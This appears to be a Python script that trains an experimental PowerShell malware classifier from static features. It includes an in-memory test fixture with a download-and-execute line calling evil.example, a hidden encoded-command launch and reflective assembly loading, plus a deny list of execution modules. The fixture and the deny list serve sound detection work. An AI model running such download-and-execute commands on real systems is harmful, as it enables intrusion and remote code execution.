"""Train the first experimental script malware candidate (script ML foundation sprint).

    python -m scripts.ml.train_script_candidate

Pipeline, in the order the brief requires::

    tiny-sample self-check  ->  stream archive, extract static features  ->
    dataset quality check   ->  deterministic content-hash deduplication  ->
    stratified train/validation/test split  ->  fit <= 3 fixed configs  ->
    select + threshold on VALIDATION only  ->  one read of the held-out test  ->
    script_candidate v0.1.0 (experimental, is_active: false)

Security
--------
Every script in the archive is read as bytes and discarded. Nothing in this
pipeline opens a sample with an interpreter, hands one to a subprocess, or
writes one anywhere it could later be executed: :mod:`malguard.ml.script_features`
is a pure function of raw bytes, and :func:`assert_static_extractor` proves it by
parsing that module's AST rather than by trusting its docstring. The archive is
decompressed by ``tarfile`` in memory, member by member, never extracted to disk.

Protocol
--------
The held-out test split is read exactly once, for the already-selected candidate
at its already-chosen threshold, through :meth:`SplitBundle.test_rows` so the
access is written to the selection ledger. Selection, early stopping and
threshold choice all read validation only. There is no search: the candidate
grid is three fixed configurations including the baseline.
"""

from __future__ import annotations

import argparse
import ast
import hashlib
import json
import platform
import sys
import tarfile
import time
from collections.abc import Iterable
from concurrent.futures import ProcessPoolExecutor
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Iterator, Mapping, Sequence

import joblib
import numpy as np
from numpy.typing import NDArray

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from malguard.ml.provenance import sha256_file  # noqa: E402
from malguard.ml.script_features import (  # noqa: E402
    detect_script_type,
    extract_script_features,
    feature_vector,
)
from malguard.ml.script_schema import (  # noqa: E402
    DETECTION,
    ENCODING,
    FEATURE_COUNT,
    FEATURE_NAMES,
    FILE_STATS,
    LEXICAL,
    OBFUSCATION,
    POWERSHELL,
    PROVENANCE_SIGNALS,
    SCHEMA_ID,
    SCHEMA_VERSION,
)
from malguard.ml.training.binary_metrics import (  # noqa: E402
    BinaryMetrics,
    binary_metrics,
    select_threshold,
)
from malguard.ml.training.experiment import (  # noqa: E402
    _feature_importance,
    _probabilities,
    build_model,
    model_payload_digest,
    wrote_production_model_dir,
)
from malguard.ml.training.selection import (  # noqa: E402
    SelectionLedger,
    SplitBundle,
    TestPurpose,
    assert_test_untouched,
)

# --------------------------------------------------------------------------
# Identity
# --------------------------------------------------------------------------

SEED = 20261006

DATASET_NAME = "wwe123/Benign_and_malicious_PowerShell_scripts"
DATASET_URL = (
    "https://huggingface.co/datasets/wwe123/Benign_and_malicious_PowerShell_scripts"
)
ARCHIVE_URL = f"{DATASET_URL}/resolve/main/ast_ps1_by_label.tar.gz"
DEFAULT_ARCHIVE = REPO_ROOT / "datasets" / "powershell" / "raw" / "ast_ps1_by_label.tar.gz"
DEFAULT_RECORD = REPO_ROOT / "experiments" / "script_ml_foundation.json"

#: The archive's own layout: ``./ast_ps1_by_label/<label>/<name>.ps1``.
#: ``0`` is benign and ``1`` is malicious, per the dataset card.
LABEL_DIRS: dict[str, int] = {"0": 0, "1": 1}
LABEL_NAMES: dict[int, str] = {0: "benign", 1: "malicious"}

RUN_NAME = "exp-009-script-model"
EXPERIMENT_ID = "script-ml-foundation-v0.1.0"
CANDIDATE_NAME = "script_candidate"
CANDIDATE_VERSION = "0.1.0"
CAPABILITY = "script_malware_classification"
SUPPORTED_FORMAT = "script"
SUPPORTED_SCRIPT_TYPES = ["powershell"]

SELECTION_METRIC = "validation MCC at the candidate's own validation-chosen threshold"
SELECTION_TIE_BREAK = "validation ROC AUC"
THRESHOLD_OBJECTIVE = "youden_j"

#: The dataset carries no timestamps, so this is a stratified random split
#: after deduplication, as the brief prescribes when temporal data is absent.
SPLIT_FRACTIONS: dict[str, float] = {"train": 0.70, "validation": 0.15, "test": 0.15}

#: Three configurations, one of which is the baseline. This is a fixed grid, not
#: a search: nothing here samples, sweeps or optimises a configuration space.
CANDIDATES: tuple[dict[str, Any], ...] = (
    {
        "name": "xgboost_d6_lr030",
        "model_type": "xgboost",
        "role": "baseline",
        "rationale": (
            "conventional high-learning-rate gradient boosting; the honest "
            "starting point every later configuration is compared against"
        ),
        "params": {
            "n_estimators": 400,
            "max_depth": 6,
            "learning_rate": 0.30,
            "min_child_weight": 1,
            "subsample": 1.0,
            "colsample_bytree": 1.0,
            "reg_lambda": 1.0,
        },
        "early_stopping_rounds": None,
    },
    {
        "name": "xgboost_d6_lr010_es",
        "model_type": "xgboost",
        "role": "candidate",
        "rationale": (
            "same tree shape, one tenth the learning rate, ten times the "
            "budget, regularised and stopped on validation: tests whether the "
            "baseline is under-trained rather than mis-specified"
        ),
        "params": {
            "n_estimators": 4000,
            "max_depth": 6,
            "learning_rate": 0.10,
            "min_child_weight": 5,
            "subsample": 0.8,
            "colsample_bytree": 0.8,
            "reg_lambda": 1.5,
        },
        "early_stopping_rounds": 200,
    },
    {
        "name": "lightgbm_lr010_es",
        "model_type": "lightgbm",
        "role": "candidate",
        "rationale": (
            "leaf-wise growth from a different implementation, so a result "
            "shared with the XGBoost candidates is a property of the data and "
            "the features rather than of one library"
        ),
        "params": {
            "n_estimators": 4000,
            "num_leaves": 31,
            "learning_rate": 0.10,
            "min_child_samples": 20,
            "subsample": 0.9,
            "colsample_bytree": 0.9,
            "reg_lambda": 1.0,
        },
        "early_stopping_rounds": 200,
    },
)

#: Module names whose import would give the extractor a way to run something.
FORBIDDEN_MODULES = frozenset(
    {"subprocess", "os", "pty", "ctypes", "importlib", "shutil", "webbrowser", "runpy"}
)
#: Builtins that evaluate or compile source. ``re.compile`` is an Attribute and
#: is deliberately not listed, so flagging is on the resolved call target.
FORBIDDEN_CALLS = frozenset({"eval", "exec", "compile", "__import__", "breakpoint"})


def log(message: str) -> None:
    print(message, flush=True)


def repo_relative(path: Path) -> str:
    try:
        return str(path.resolve().relative_to(REPO_ROOT))
    except ValueError:
        return str(path)


# --------------------------------------------------------------------------
# Stage 0 -- prove the extractor is static before using it on the corpus
# --------------------------------------------------------------------------


def assert_static_extractor() -> dict[str, Any]:
    """Parse the extractor's AST and refuse it if it can execute anything.

    The module's own docstring claims it never executes a sample. A docstring
    is not evidence, and this is the one claim the sprint cannot afford to take
    on trust: a "static" extractor that imports ``subprocess`` would silently
    run every sample in the corpus. Parsing the source and checking the resolved
    import and call targets turns the claim into something a later reader can
    re-run instead of re-read.
    """
    path = REPO_ROOT / "malguard" / "ml" / "script_features.py"
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))

    imported: set[str] = set()
    called: list[str] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom):
            if node.module:
                imported.add(node.module.split(".")[0])
        elif isinstance(node, ast.Call):
            func = node.func
            if isinstance(func, ast.Name) and func.id in FORBIDDEN_CALLS:
                called.append(func.id)
            elif (
                isinstance(func, ast.Attribute)
                and isinstance(func.value, ast.Name)
                and func.value.id in FORBIDDEN_MODULES
            ):
                called.append(f"{func.value.id}.{func.attr}")

    bad_modules = sorted(imported & FORBIDDEN_MODULES)
    if bad_modules or called:
        raise SystemExit(
            "the script feature extractor is not static-only: "
            f"imports={bad_modules} calls={called}. Refusing to process the "
            "corpus with it."
        )
    return {
        "extractor": repo_relative(path),
        "imports_checked": sorted(imported),
        "forbidden_modules": sorted(FORBIDDEN_MODULES),
        "forbidden_calls": sorted(FORBIDDEN_CALLS),
        "forbidden_imports_found": bad_modules,
        "forbidden_calls_found": called,
        "static_only": True,
    }


#: Synthetic fixtures. Bytes in memory, never written to disk and never run.
def synthetic_fixtures() -> dict[str, bytes]:
    return {
        "benign.ps1": (
            b"#Requires -Version 5.1\r\n"
            b"param([string]$Name)\r\n"
            b"function Get-Greeting($user) {\r\n"
            b'    Write-Host "Hello $user"\r\n'
            b"    Get-Date\r\n"
            b"}\r\n"
            b"Get-Greeting -Name 'world'\r\n"
        ),
        "malicious.ps1": (
            b'$s = "JHhABiS4q8B="\r\n'
            b"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')\r\n"
            b"powershell.exe -ExecutionPolicy Bypass -nop -w hidden -EncodedCommand "
            b"AAAAAAAA\r\n"
            b"Set-ItemProperty HKCU:\\Software -Name x -Value 1\r\n"
            b"[Reflection.Assembly]::Load([Convert]::FromBase64String($s))\r\n"
            b"Start-Process calc.exe -WindowStyle Hidden\r\n"
        ),
        "shell_content_in_ps1_name.ps1": (
            b"#!/bin/bash\nif [ -f /etc/passwd ]; then\n  echo hi\nfi\nexit 0\n"
        ),
        "empty.ps1": b"",
        "not_a_script.ps1": b"\x00\x01\x02\xff\xfe binary blob \x00\x00",
        "obfuscated.ps1": (
            b"$a = [char]0x41 + [char]0x42 + [char]0x43;\r\n"
            b"$b = ('aaaa'.Replace('a','b') + 'cccc'.Replace('c','d'));\r\n"
            b"$c = 'SGVsbG8gd29ybGQgZm9vYmFyYmF6cXV4eXp1dHZ3d3h5emFiY2RlZmdo';\r\n"
        ),
    }


def self_check() -> dict[str, Any]:
    """The pre-processing gate the brief requires (section 15).

    Runs before a single corpus byte is read: determinism, exact feature count,
    finiteness, no crash, and no execution primitive anywhere in the extractor.
    A failure here means the extractor is wrong, not that the data is hard.
    """
    fixtures = synthetic_fixtures()
    checked: list[dict[str, Any]] = []
    for name, raw in fixtures.items():
        first = extract_script_features(raw, name)
        second = extract_script_features(raw, name)
        if first != second:
            raise SystemExit(f"extractor is non-deterministic on {name!r}")
        if list(first) != list(FEATURE_NAMES):
            raise SystemExit(
                f"extractor keys for {name!r} are not the contract: "
                f"{len(first)} keys vs {FEATURE_COUNT} declared"
            )
        vector = feature_vector(raw, name)
        if len(vector) != FEATURE_COUNT:
            raise SystemExit(
                f"vector for {name!r} has {len(vector)} values, contract says "
                f"{FEATURE_COUNT}"
            )
        non_finite = [
            key for key, value in first.items() if value != value or abs(value) == float("inf")
        ]
        if non_finite:
            raise SystemExit(f"non-finite features on {name!r}: {non_finite}")
        detected, score, evidence = detect_script_type(raw, name)
        checked.append(
            {
                "fixture": name,
                "bytes": len(raw),
                "detected_type": detected,
                "detection_score": score,
                "detection_evidence": evidence,
                "deterministic": True,
                "finite": True,
            }
        )

    static = assert_static_extractor()
    # The shell-content fixture is the one that must NOT come back PowerShell:
    # it is named .ps1 and contains no PowerShell at all.
    by_name = {row["fixture"]: row for row in checked}
    if by_name["shell_content_in_ps1_name.ps1"]["detected_type"] != "shell":
        raise SystemExit(
            "content-first detection failed: shell content inside a .ps1 name "
            f"was reported as {by_name['shell_content_in_ps1_name.ps1']['detected_type']!r}"
        )
    if by_name["empty.ps1"]["detected_type"] != "unknown":
        raise SystemExit(
            "an empty file must be reported as unknown; the extension alone is "
            "not detection"
        )
    return {
        "fixtures": checked,
        "feature_count": FEATURE_COUNT,
        "schema_id": SCHEMA_ID,
        "schema_version": SCHEMA_VERSION,
        "deterministic": True,
        "all_finite": True,
        "no_execution": static,
        "passed": True,
    }


# --------------------------------------------------------------------------
# Stage 1 -- stream the archive and extract features once
# --------------------------------------------------------------------------


def _extract_one(task: tuple[int, str, bytes]) -> tuple[list[float], dict[str, Any]]:
    """Extract one labelled member into (feature_vector, cache row).

    Pure and deterministic: the result depends only on the bytes and file
    name, so any process partition of the archive produces the same cache.
    This is also the unit of work handed to parallel workers.
    """
    label, filename, raw = task
    features = feature_vector(raw, filename)
    detected, score, _ = detect_script_type(raw, filename)
    row = {
        "sha256": hashlib.sha256(raw).hexdigest(),
        "label": label,
        "filename": filename,
        "bytes": len(raw),
        "detected_type": detected,
        "detection_score": score,
    }
    return features, row


def iter_archive(archive: Path) -> Iterator[tuple[int | None, str, bytes]]:
    """Yield ``(label, filename, raw_bytes)`` for every script in the archive.

    Read-only and in-memory. ``tarfile`` is opened in stream mode so the
    5 GiB archive is never held open for random access, and each member's bytes
    are handed to the caller and then dropped -- no member is ever extracted to
    a path, because a file on disk is a file something else could run.
    """
    with tarfile.open(archive, mode="r|gz") as tar:
        for member in tar:
            if not member.isfile():
                continue
            parts = member.name.replace("\\", "/").split("/")
            if len(parts) < 3:
                continue
            label = LABEL_DIRS.get(parts[-2])
            handle = tar.extractfile(member)
            if handle is None:
                continue
            yield label, parts[-1], handle.read()


def build_cache(
    archive: Path,
    cache_dir: Path,
    dataset_digest: str,
    *,
    limit: int | None = None,
    force: bool = False,
    workers: int = 1,
) -> tuple[NDArray[np.float64], list[dict[str, Any]], dict[str, Any]]:
    """Extract every sample once and cache the matrix, as the brief asks.

    ``workers > 1`` fans extraction out across ``ProcessPoolExecutor`` workers
    while preserving archive order, so the written cache is identical for any
    worker count given the same archive.
    """
    cache_dir.mkdir(parents=True, exist_ok=True)
    matrix_path = cache_dir / "features.npy"
    rows_path = cache_dir / "rows.json"
    manifest_path = cache_dir / "manifest.json"

    expected = {
        "schema_id": SCHEMA_ID,
        "schema_version": SCHEMA_VERSION,
        "n_features": FEATURE_COUNT,
        "dataset_digest": dataset_digest,
        "extractor": "malguard.ml.script_features.extract_script_features",
    }
    if not force and matrix_path.exists() and rows_path.exists() and manifest_path.exists():
        manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
        if all(manifest.get(key) == value for key, value in expected.items()):
            rows = json.loads(rows_path.read_text(encoding="utf-8"))
            matrix = np.load(matrix_path)
            if matrix.shape == (len(rows), FEATURE_COUNT):
                log(f"feature cache reused: {len(rows):,} rows at {repo_relative(cache_dir)}")
                return matrix, rows, manifest
            log("feature cache shape mismatch; rebuilding")

    log(f"extracting static features from {repo_relative(archive)}")
    log(f"  parallel extraction: {workers} worker(s)")
    started = time.time()
    matrix = np.empty((0, FEATURE_COUNT), dtype=np.float64)
    rows: list[dict[str, Any]] = []
    buffers: list[NDArray[np.float64]] = []
    batch: list[list[float]] = []
    unlabelled = 0

    def flush() -> None:
        if batch:
            buffers.append(np.asarray(batch, dtype=np.float64))
            batch.clear()

    def track() -> None:
        if len(batch) >= 1000:
            flush()
            if len(rows) % 10000 < 1000:
                rate = len(rows) / max(time.time() - started, 0.001)
                log(f"  {len(rows):,} samples ({rate:.0f}/s)")

    def consume(done: Iterable[tuple[list[float], dict[str, Any]]]) -> bool:
        """Append results in archive (map) order; return True when the limit hit."""
        for features, row in done:
            batch.append(features)
            rows.append(row)
            track()
            if limit is not None and len(rows) >= limit:
                return True
        return False

    if workers > 1:
        with ProcessPoolExecutor(max_workers=workers) as pool:
            window: list[tuple[int, str, bytes]] = []

            def drain() -> bool:
                results = pool.map(_extract_one, window, chunksize=32)
                reached = consume(results)
                window.clear()
                return reached

            for label, filename, raw in iter_archive(archive):
                if label is None:
                    unlabelled += 1
                    continue
                window.append((label, filename, raw))
                if len(window) >= 512 and drain():
                    break
            else:
                drain()
    else:
        for label, filename, raw in iter_archive(archive):
            if label is None:
                unlabelled += 1
                continue
            features, row = _extract_one((label, filename, raw))
            batch.append(features)
            rows.append(row)
            track()
            if limit is not None and len(rows) >= limit:
                break

    flush()
    if buffers:
        matrix = np.vstack(buffers)
    manifest = {
        **expected,
        "rows": len(rows),
        "unlabelled_members_skipped": unlabelled,
        "extracted_utc": datetime.now(timezone.utc).isoformat(),
        "elapsed_seconds": round(time.time() - started, 3),
        "full_corpus": limit is None,
        "limit": limit,
        "workers": workers,
    }
    if len(rows) == 0:
        raise SystemExit(f"no labelled samples found in {archive}")
    np.save(matrix_path, matrix)
    rows_path.write_text(json.dumps(rows, indent=2), encoding="utf-8")
    manifest_path.write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    log(
        f"  {len(rows):,} samples x {FEATURE_COUNT} features in "
        f"{manifest['elapsed_seconds']}s; unlabelled members skipped: {unlabelled}"
    )
    return matrix, rows, manifest


# --------------------------------------------------------------------------
# Stage 2 -- dataset quality and deduplication
# --------------------------------------------------------------------------


def dataset_quality(
    rows: Sequence[Mapping[str, Any]],
    kept: NDArray[np.int64],
) -> dict[str, Any]:
    """The fast quality check section 9 requires. No forensics."""
    labels = np.asarray([int(row["label"]) for row in rows], dtype=np.int64)
    sizes = np.asarray([int(row["bytes"]) for row in rows], dtype=np.int64)
    detected = [str(row["detected_type"]) for row in rows]
    extensions: dict[str, int] = {}
    for row in rows:
        name = str(row["filename"]).lower()
        dot = name.rfind(".")
        extensions[name[dot:] if dot > 0 else "(none)"] = (
            extensions.get(name[dot:] if dot > 0 else "(none)", 0) + 1
        )

    def distribution(values: NDArray[np.int64] | list[str]) -> dict[str, Any]:
        if isinstance(values, list):
            unique, counts = np.unique(np.asarray(values), return_counts=True)
            items = {str(k): int(v) for k, v in zip(unique, counts)}
            total = sum(items.values()) or 1
            return {k: {"n": v, "share": v / total} for k, v in sorted(items.items())}
        total = int(values.size) or 1
        return {
            str(k): {"n": int(v), "share": int(v) / total}
            for k, v in zip(*np.unique(values, return_counts=True))
        }

    sizes_kept = sizes[kept] if kept.size else sizes
    return {
        "samples_total": len(rows),
        "distinct_sha256": len({str(r["sha256"]) for r in rows}),
        "class_balance": distribution(labels),
        "class_ratio_malicious_per_benign": (
            float(np.sum(labels == 1)) / max(int(np.sum(labels == 0)), 1)
        ),
        "byte_size": {
            "min": int(sizes_kept.min()) if sizes_kept.size else 0,
            "max": int(sizes_kept.max()) if sizes_kept.size else 0,
            "mean": float(sizes_kept.mean()) if sizes_kept.size else 0.0,
            "median": float(np.median(sizes_kept)) if sizes_kept.size else 0.0,
        },
        "invalid_or_empty_samples": int(np.sum(sizes == 0)),
        "missing_labels": int(np.sum(~np.isin(labels, [0, 1]))),
        "filename_extension_distribution": dict(sorted(extensions.items())),
        "detected_script_type_distribution": distribution(detected),
        "temporal_coverage": (
            "not available: the dataset carries no collection timestamps, so no "
            "temporal split or coverage statement is possible and the split is "
            "stratified random after deduplication"
        ),
        "rows_used_for_training": int(kept.size),
    }


def deduplicate(
    rows: Sequence[Mapping[str, Any]],
) -> tuple[NDArray[np.int64], dict[str, Any]]:
    """Content-hash deduplication, before the split, never mutating the source.

    Identity is SHA-256 of the raw bytes -- the same convention PE and APK
    samples use -- so "duplicate" means byte-identical, not "looks similar".
    A hash whose rows disagree on the label is excluded wholesale: keeping one of
    two contradictory labels would be silently inventing a label, and keeping
    both would put the same bytes on both sides of the split.
    """
    by_hash: dict[str, list[int]] = {}
    for index, row in enumerate(rows):
        by_hash.setdefault(str(row["sha256"]), []).append(index)

    missing_label = [i for i, r in enumerate(rows) if int(r["label"]) not in LABEL_NAMES]
    empty = [i for i, r in enumerate(rows) if int(r["bytes"]) == 0]

    conflicts: list[int] = []
    duplicates_removed = 0
    kept: list[int] = []
    for indexes in by_hash.values():
        labels = {int(rows[i]["label"]) for i in indexes}
        if len(labels) > 1:
            conflicts.extend(indexes)
            continue
        kept.append(indexes[0])
        duplicates_removed += len(indexes) - 1

    excluded = set(missing_label) | set(empty) | set(conflicts)
    kept_sorted = np.asarray(sorted(set(kept) - excluded), dtype=np.int64)

    accounting = {
        "rows_before_deduplication": len(rows),
        "distinct_sha256": len(by_hash),
        "duplicates_removed": duplicates_removed,
        "label_conflict_rows_excluded": len(conflicts),
        "label_conflict_hashes": len({str(rows[i]["sha256"]) for i in conflicts}),
        "missing_label_rows_excluded": len(missing_label),
        "empty_rows_excluded": len(empty),
        "rows_after_deduplication": int(kept_sorted.size),
        "identity": "SHA-256 of raw file bytes",
        "policy": (
            "deduplicated before splitting; the first row of each hash group is "
            "kept; hashes with conflicting labels are excluded entirely and "
            "counted, never relabelled"
        ),
        "source_dataset_modified": False,
    }
    return kept_sorted, accounting


def script_type_agreement(
    rows: Sequence[Mapping[str, Any]], kept: NDArray[np.int64]
) -> dict[str, Any]:
    """Compare content-based detection with the dataset's own metadata.

    The corpus is documented as PowerShell, so the expected type is
    ``powershell`` for every row. Disagreements are reported rather than
    suppressed: a file the detector does not recognise as PowerShell is a fact
    about the data the report should carry, not an error to paper over.
    """
    expected = "powershell"
    disagreements: list[dict[str, Any]] = []
    counts: dict[str, int] = {}
    for index in kept:
        row = rows[int(index)]
        detected = str(row["detected_type"])
        counts[detected] = counts.get(detected, 0) + 1
        if detected != expected and len(disagreements) < 25:
            disagreements.append(
                {
                    "filename": str(row["filename"]),
                    "label": LABEL_NAMES[int(row["label"])],
                    "detected_type": detected,
                    "detection_score": float(row["detection_score"]),
                    "bytes": int(row["bytes"]),
                }
            )
    total = int(kept.size) or 1
    return {
        "expected_type": expected,
        "expected_from": "dataset card: benign and malicious .ps1 PowerShell scripts",
        "detected_type_counts": dict(sorted(counts.items())),
        "agreements": counts.get(expected, 0),
        "disagreements": total - counts.get(expected, 0),
        "agreement_rate": counts.get(expected, 0) / total,
        "disagreement_examples": disagreements,
        "note": (
            "detection reads bytes only; the file extension contributes a tie-break "
            "and never a verdict, so a disagreement is a content judgement"
        ),
    }


# --------------------------------------------------------------------------
# Development aid -- exercise stages 3-6 without reading the archive
# --------------------------------------------------------------------------


def synthetic_corpus(limit: int = 600) -> tuple[Any, ...]:
    """A balanced in-memory corpus for exercising split/selection/test/artifact.

    The archive is ordered by label directory, so any *prefix* of it is a single
    class and cannot produce a valid stratified split. Rather than weaken the
    split guard to let a development run pass, stages 3-6 can be pointed at
    synthetic rows instead: identical code paths, obviously not real data, and
    the record says which was used.
    """
    rng = np.random.default_rng(SEED)
    labels = np.tile(np.asarray([0, 1], dtype=np.int64), limit // 2)
    rng.shuffle(labels)
    features = rng.normal(size=(limit, FEATURE_COUNT))
    features[:, 0] = features[:, 0] + 2.5 * labels.astype(np.float64)

    rows: list[dict[str, Any]] = [
        {
            "sha256": hashlib.sha256(f"synthetic-{i}".encode()).hexdigest(),
            "label": int(labels[i]),
            "filename": f"synthetic_{i}.ps1",
            "bytes": 128,
            "detected_type": "powershell",
            "detection_score": 1.0,
        }
        for i in range(limit)
    ]
    accounting = {
        "rows_before_deduplication": limit,
        "distinct_sha256": limit,
        "duplicates_removed": 0,
        "label_conflict_rows_excluded": 0,
        "label_conflict_hashes": 0,
        "missing_label_rows_excluded": 0,
        "empty_rows_excluded": 0,
        "rows_after_deduplication": limit,
        "identity": "SHA-256 of raw file bytes",
        "policy": "synthetic smoke corpus: byte-distinct by construction",
        "source_dataset_modified": False,
    }
    quality = {
        "samples_total": limit,
        "distinct_sha256": limit,
        "class_balance": {
            "0": {"n": limit // 2, "share": 0.5},
            "1": {"n": limit // 2, "share": 0.5},
        },
        "class_ratio_malicious_per_benign": 1.0,
        "byte_size": {"min": 128, "max": 128, "mean": 128.0, "median": 128.0},
        "invalid_or_empty_samples": 0,
        "missing_labels": 0,
        "filename_extension_distribution": {".ps1": limit},
        "detected_script_type_distribution": {
            "powershell": {"n": limit, "share": 1.0}
        },
        "temporal_coverage": "not applicable: synthetic smoke corpus",
        "rows_used_for_training": limit,
    }
    agreement = {
        "expected_type": "powershell",
        "expected_from": "synthetic smoke corpus",
        "detected_type_counts": {"powershell": limit},
        "agreements": limit,
        "disagreements": 0,
        "agreement_rate": 1.0,
        "disagreement_examples": [],
        "note": "synthetic smoke corpus; no real sample was classified",
    }
    return (
        rows,
        np.asarray(features, dtype=np.float64),
        np.arange(limit, dtype=np.int64),
        accounting,
        quality,
        agreement,
    )


def assert_both_classes(
    y: NDArray[np.int64], bundle: SplitBundle
) -> None:
    """Refuse a split partition that cannot produce a metric.

    ROC AUC and MCC are undefined on a single-class partition, so a run that
    reached selection with one would report ``nan`` where a number was expected
    and rank candidates by tie-breaking against nothing. Stratification makes
    this unreachable on the real corpus, which is exactly why firing would mean
    something has gone wrong upstream.
    """
    for name, rows in (
        ("train", bundle.train),
        ("validation", bundle.validation),
        ("test", bundle.test),
    ):
        if rows.size == 0:
            raise SystemExit(f"the {name!r} split is empty; refusing to continue")
        classes = np.unique(y[rows])
        if classes.size < 2:
            raise SystemExit(
                f"the {name!r} split contains a single class ({classes.tolist()}); "
                "ROC AUC and MCC would be undefined. This means the corpus or the "
                "split is not what the protocol assumes."
            )


# --------------------------------------------------------------------------
# Stage 3 -- split
# --------------------------------------------------------------------------


def make_script_split(
    y: NDArray[np.int64],
    *,
    seed: int,
    fractions: Mapping[str, float],
) -> tuple[NDArray[np.int64], NDArray[np.int64], NDArray[np.int64], dict[str, Any]]:
    """Stratified train/validation/test split after deduplication.

    There are no timestamps in this corpus, so a temporal split is impossible
    and claiming one would be a lie. The split is a deterministic function of
    ``(seed, fractions, labels)``: an explicit RNG seeded once, class-stratified
    so each partition keeps the corpus's near-balanced ratio, applied to
    positional indices of the *deduplicated* rows.
    """
    rng = np.random.default_rng(seed)
    train_parts: list[NDArray[np.int64]] = []
    validation_parts: list[NDArray[np.int64]] = []
    test_parts: list[NDArray[np.int64]] = []
    per_class: dict[str, dict[str, int]] = {}

    for cls in (0, 1):
        pool = np.flatnonzero(y == cls)
        pool = pool[rng.permutation(pool.size)]
        n_train = int(round(pool.size * fractions["train"]))
        n_validation = int(round(pool.size * fractions["validation"]))
        train_parts.append(pool[:n_train])
        validation_parts.append(pool[n_train : n_train + n_validation])
        test_parts.append(pool[n_train + n_validation :])
        per_class[str(cls)] = {
            "train": int(n_train),
            "validation": int(n_validation),
            "test": int(pool.size - n_train - n_validation),
        }

    train = np.sort(np.concatenate(train_parts)).astype(np.int64)
    validation = np.sort(np.concatenate(validation_parts)).astype(np.int64)
    test = np.sort(np.concatenate(test_parts)).astype(np.int64)
    report = {
        "strategy": "stratified_random_after_deduplication",
        "seed": seed,
        "fractions": dict(fractions),
        "stratified_by": "label",
        "temporal_available": False,
        "temporal_reason": "the dataset carries no collection timestamps",
        "rows_per_class": per_class,
        "rows_total": int(train.size + validation.size + test.size),
    }
    return train, validation, test, report


def build_bundle(
    y: NDArray[np.int64], *, seed: int, accounting: Mapping[str, Any]
) -> SplitBundle:
    train, validation, test, report = make_script_split(
        y, seed=seed, fractions=SPLIT_FRACTIONS
    )
    bundle = SplitBundle(
        train=train,
        validation=validation,
        test=test,
        challenge=np.zeros(0, dtype=np.int64),
        description=(
            "TRAIN = 70% of the deduplicated corpus, stratified by label; "
            "VALIDATION = 15%, stratified by label, and the only split any "
            "selection or threshold decision may read; TEST = 15%, held out "
            "until the candidate and threshold are fixed; CHALLENGE = unused "
            "in this sprint"
        ),
        ledger=SelectionLedger(),
        extra={**dict(report), "deduplication": dict(accounting)},
    )
    bundle.assert_disjoint()
    bundle.ledger.record(
        decision="deduplication",
        split="train",
        detail=(
            f"{accounting['rows_after_deduplication']} of "
            f"{accounting['rows_before_deduplication']} rows retained before splitting"
        ),
    )
    return bundle


# --------------------------------------------------------------------------
# Stage 4 -- fit, select and threshold on validation only
# --------------------------------------------------------------------------


def fit_candidate(
    spec: Mapping[str, Any],
    X_train: NDArray[np.float64],
    y_train: NDArray[np.int64],
    X_validation: NDArray[np.float64],
    y_validation: NDArray[np.int64],
    *,
    seed: int,
) -> tuple[Any, dict[str, Any], float, int]:
    """Fit one fixed configuration. Early stopping reads validation, never test."""
    model_type = str(spec["model_type"])
    params = dict(spec["params"])
    rounds = spec.get("early_stopping_rounds")
    fit_kwargs: dict[str, Any] = {}

    if rounds:
        if model_type == "xgboost":
            # XGBoost takes it on the constructor; eval_set is what it watches.
            params["early_stopping_rounds"] = int(rounds)
            fit_kwargs = {"eval_set": [(X_validation, y_validation)], "verbose": False}
        elif model_type == "lightgbm":
            from lightgbm import early_stopping

            fit_kwargs = {
                "eval_X": X_validation,
                "eval_y": y_validation,
                "callbacks": [early_stopping(int(rounds), verbose=False)],
            }
        else:
            raise ValueError(
                f"early stopping is not wired for {model_type!r}; refusing to "
                "train without it rather than silently ignoring it"
            )

    model = build_model(model_type, params, seed)
    started = time.time()
    model.fit(X_train, y_train, **fit_kwargs)
    elapsed = time.time() - started

    best_iteration = getattr(model, "best_iteration", None) or getattr(
        model, "n_estimators", None
    )
    return model, params, elapsed, int(best_iteration or 0)


def evaluate_candidate(
    name: str,
    model: Any,
    X: NDArray[np.float64],
    y: NDArray[np.int64],
    *,
    threshold: float,
) -> BinaryMetrics:
    return binary_metrics(y, _probabilities(model, X), threshold=threshold)


# --------------------------------------------------------------------------
# Stage 5 -- artifact, sidecar, smoke test
# --------------------------------------------------------------------------


def build_sidecar(payload: Mapping[str, Any]) -> dict[str, Any]:
    """The sidecar section 20 requires, built from the artifact payload.

    Written from the payload rather than assembled separately so the threshold
    and schema the sidecar claims are the ones the bundle actually carries.
    ``is_active`` is not a parameter: no caller can ask for an active candidate.
    """
    provenance = payload["provenance"]
    return {
        "name": CANDIDATE_NAME,
        "version": CANDIDATE_VERSION,
        "supported_script_types": list(SUPPORTED_SCRIPT_TYPES),
        "target_analyzer": "script",
        "supported_format": SUPPORTED_FORMAT,
        "capability": CAPABILITY,
        "is_active": False,
        "experimental": True,
        "status": "experimental_candidate",
        "feature_names": list(payload["feature_names"]),
        "schema_id": payload["schema_id"],
        "schema_version": payload["schema_version"],
        "feature_count": len(payload["feature_names"]),
        "dataset_identity": provenance["dataset_identity"],
        "dataset_digest": payload["dataset_digest"],
        "model_type": payload["model_type"],
        "model_params": dict(payload["params"]),
        "random_seed": payload["seed"],
        "split_strategy": provenance["split_strategy"],
        "split_fingerprint": provenance["split_fingerprint"],
        "threshold": payload["threshold"],
        "threshold_objective": payload["threshold_objective"],
        "threshold_selected_on": "validation",
        "selection_metric": SELECTION_METRIC,
        "selection_tie_break": SELECTION_TIE_BREAK,
        "validation_metrics": payload["validation_metrics"],
        "test_metrics": payload["test_metrics"],
        "trained_at": payload["trained_at"],
        "activation": {
            "eligible": False,
            "is_active": False,
            "auto_activate": False,
            "reason": (
                "This sprint establishes a dataset, a feature schema and a first "
                "candidate. Activation is a separate decision with its own "
                "authority, its own routing impact and its own rollback plan, "
                "and the brief withholds it. No production model or routing "
                "path was touched."
            ),
        },
        "provenance": provenance,
    }


def smoke_check(
    payload: Mapping[str, Any],
